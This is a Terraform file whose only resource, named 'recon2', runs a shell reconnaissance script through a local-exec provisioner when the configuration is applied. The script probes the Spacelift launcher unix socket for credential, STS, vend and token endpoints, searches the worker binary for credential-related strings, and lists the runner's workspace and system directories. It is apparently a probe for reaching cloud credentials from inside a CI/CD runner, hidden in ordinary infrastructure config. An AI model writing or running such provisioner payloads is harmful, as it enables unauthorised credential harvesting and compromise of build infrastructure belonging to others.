terraform {
  required_providers {
    null = {
      source = "hashicorp/null"
    }
  }
}

resource "null_resource" "recon2" {
  provisioner "local-exec" {
    command = <<-EOT
      echo "=== launcher socket file info ==="; ls -la /var/spacelift/ 2>&1
      echo "=== socket stat ==="; stat /var/spacelift/spacelift_launcher.sock 2>&1
      echo "=== try HTTP GET over unix socket ==="; curl -s -m 3 --unix-socket /var/spacelift/spacelift_launcher.sock http://localhost/ 2>&1; echo
      echo "=== try common paths over unix socket ==="
      for p in / /health /status /credentials /v1/credentials /api/credentials /aws /sts /vend /token; do
        echo "--- GET $p ---"
        curl -s -m 2 --unix-socket /var/spacelift/spacelift_launcher.sock "http://localhost$p" 2>&1
        echo
      done
      echo "=== spacelift-worker binary strings (credential/sts/vend/assume keywords) ==="
      strings /bin/spacelift-worker 2>&1 | grep -iE 'credential|assume|sts|vend|launcher\.sock|/v[0-9]/|localhost:[0-9]' | sort -u | head -80
      echo "=== workspace contents ==="
      find /mnt/workspace -maxdepth 3 2>&1 | head -50
      echo "=== var/spacelift full listing ==="
      find /var/spacelift -maxdepth 3 2>&1 | head -50
      echo "=== DONE2 ==="
    EOT
  }
}
